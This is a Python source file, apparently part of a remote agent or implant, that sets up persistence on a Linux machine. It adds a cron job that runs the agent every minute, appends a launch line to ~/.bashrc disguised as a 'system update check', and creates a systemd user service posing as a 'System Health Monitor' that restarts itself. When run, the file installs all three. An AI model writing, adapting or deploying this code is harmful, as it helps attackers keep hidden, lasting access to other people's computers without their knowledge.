import os, sys, platform, subprocess, shutil, stat

AGENT_PATH = os.path.abspath(sys.argv[0])   # path to current agent binary

def persist_cron():
    """Add cron job — runs agent every minute"""
    cron_line = f"* * * * * /usr/bin/python3 {AGENT_PATH} >/dev/null 2>&1"
    result = subprocess.run(
        f'(crontab -l 2>/dev/null; echo "{cron_line}") | crontab -',
        shell=True, capture_output=True, text=True
    )
    return "[+] Cron persistence set" if result.returncode == 0 else f"[!] Cron failed: {result.stderr}"

def persist_bashrc():
    """Append agent launch to ~/.bashrc (runs on every shell open)"""
    bashrc = os.path.expanduser("~/.bashrc")
    line   = f'\n# system update check\n/usr/bin/python3 {AGENT_PATH} &\n'
    try:
        with open(bashrc, "a") as f:
            f.write(line)
        return "[+] .bashrc persistence set"
    except Exception as e:
        return f"[!] .bashrc failed: {e}"

def persist_systemd():
    """Create a systemd user service (survives reboots)"""
    service_content = f"""[Unit]
Description=System Health Monitor
After=network.target

[Service]
ExecStart=/usr/bin/python3 {AGENT_PATH}
Restart=always
RestartSec=30

[Install]
WantedBy=default.target
"""
    service_dir  = os.path.expanduser("~/.config/systemd/user")
    service_file = os.path.join(service_dir, "sysmon.service")
    os.makedirs(service_dir, exist_ok=True)
    try:
        with open(service_file, "w") as f:
            f.write(service_content)
        subprocess.run("systemctl --user daemon-reload", shell=True)
        subprocess.run("systemctl --user enable sysmon.service", shell=True)
        subprocess.run("systemctl --user start  sysmon.service", shell=True)
        return "[+] systemd persistence set"
    except Exception as e:
        return f"[!] systemd failed: {e}"

def remove_persistence():
    """Remove all persistence mechanisms"""
    # Remove cron
    subprocess.run("crontab -l | grep -v agent.py | crontab -", shell=True)
    # Remove from .bashrc
    bashrc = os.path.expanduser("~/.bashrc")
    if os.path.exists(bashrc):
        with open(bashrc, "r") as f:
            lines = f.readlines()
        with open(bashrc, "w") as f:
            f.writelines(l for l in lines if "agent.py" not in l and "system update check" not in l)
    # Stop systemd service
    subprocess.run("systemctl --user stop   sysmon.service 2>/dev/null", shell=True)
    subprocess.run("systemctl --user disable sysmon.service 2>/dev/null", shell=True)
    return "[+] All persistence removed"

if __name__ == "__main__":
    print(persist_cron())
    print(persist_bashrc())
    print(persist_systemd())
